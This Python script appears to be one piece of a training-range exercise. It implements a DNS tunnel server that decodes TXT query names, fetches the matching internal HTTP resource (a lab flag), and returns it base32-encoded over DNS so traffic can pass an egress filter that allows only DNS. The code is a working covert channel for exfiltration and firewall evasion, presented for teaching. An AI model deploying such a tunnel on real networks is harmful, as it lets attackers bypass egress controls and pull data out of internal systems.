#!/usr/bin/env python3
"""L7 DNS 隧道 —— 边界机侧权威 DNS 服务端（Python 标准库实现）。

原理
- 把请求编码进 TXT 查询的子域名，如 get.internal.8000.flag-l7.t.lab。
- 服务端解析出目标，从内网取回内容，塞进 TXT 记录返回。
- 全程只走 UDP 53。在"只放行 DNS"的环境里，这是最后一条通道。

为什么不用 iodine
- iodine 是真实软件、功能完整，但靠 tun 接口转发 IP 包。
- 本靶场的 macOS Docker Desktop 内核不允许 tun 转帧（实测 ping 报
  Invalid argument），所以这里用 stdlib 复刻 DNS 数据通道部分，
  保留教学价值，不依赖内核特性。真机上 iodine 是更好的选择。

协议（单包往返，flag 体积足够）
- 查询：get.<host>.<port>.<path-marker>.t.lab，path 里的 / 用 - 代替
- 响应：TXT 记录，值为 base32(响应正文)，按 255 字节分字符串段
"""

import base64
import socket
import struct
import threading


def parse_dns_name(data, offset):
    """解析 DNS 名称（含指针压缩），返回 (标签列表, 结束偏移)。"""
    labels = []
    jumped = False
    end = offset
    while True:
        length = data[offset]
        if length == 0:
            end = offset + 1
            break
        if length & 0xC0 == 0xC0:
            ptr = struct.unpack("!H", data[offset:offset + 2])[0] & 0x3FFF
            if not jumped:
                end = offset + 2
            jumped = True
            offset = ptr
            continue
        offset += 1
        labels.append(data[offset:offset + length])
        offset += length
    return labels, end


def fetch(host, port, path):
    """从内网服务取响应正文。"""
    s = socket.create_connection((host, port), timeout=5)
    req = (
        f"GET /{path} HTTP/1.0\r\nHost: {host}:{port}\r\n"
        "Connection: close\r\n\r\n"
    ).encode()
    s.sendall(req)
    raw = b""
    while True:
        d = s.recv(65536)
        if not d:
            break
        raw += d
    s.close()
    return raw.partition(b"\r\n\r\n")[2]


def build_response(data, txid, question_end, answer):
    """构造 DNS 响应：头 + 原问题 + 一条 TXT 记录。"""
    # 顺序：id(已单独前置), flags, qdcount, ancount, nscount, arcount
    header = txid + struct.pack("!HHHHH", 0x8180, 1, 1, 0, 0)
    question = data[12:question_end]
    encoded = base64.b32encode(answer).decode().upper().encode()
    txt = b"".join(
        bytes([len(encoded[i:i + 255])]) + encoded[i:i + 255]
        for i in range(0, len(encoded), 255)
    )
    # TXT rdata 就是长度前缀的字符串序列本身，不要再额外包一层总长度
    # （总长度已经写在 answer RR 的 rdlength 字段里）
    answer_rr = b"\xc0\x0c" + struct.pack("!HHIH", 16, 1, 60, len(txt)) + txt
    return header + question + answer_rr


def handle_query(data, addr, sock):
    """解析查询，取内容，回 TXT。"""
    if len(data) < 12:
        return
    txid = data[:2]
    qdcount = struct.unpack("!H", data[4:6])[0]
    if qdcount == 0:
        return
    labels, end = parse_dns_name(data, 12)
    qtype = struct.unpack("!H", data[end:end + 2])[0]
    if qtype != 16:  # TXT
        return

    parts = [x.decode(errors="replace") for x in labels]
    if len(parts) < 4 or parts[0] != "get":
        answer = b"ERR bad query"
    else:
        # parts 形如 ['get','internal','8000','flag-l7','t','lab']
        # 最后两段 't.lab' 是域名后缀，不属于 path
        # 客户端把 / 换成 - 才能放进域名标签，这里还原
        host, port = parts[1], parts[2]
        path = "-".join(parts[3:-2]).replace("-", "/")
        try:
            answer = fetch(host, int(port), path)
        except Exception as exc:
            answer = f"ERR {exc}".encode()

    sock.sendto(build_response(data, txid, end + 4, answer), addr)


def main():
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.bind(("0.0.0.0", 5300))
    print("[dns-server] authoritative DNS on UDP :5300 for *.t.lab", flush=True)
    while True:
        data, addr = sock.recvfrom(65535)
        threading.Thread(target=handle_query, args=(data, addr, sock), daemon=True).start()


if __name__ == "__main__":
    main()
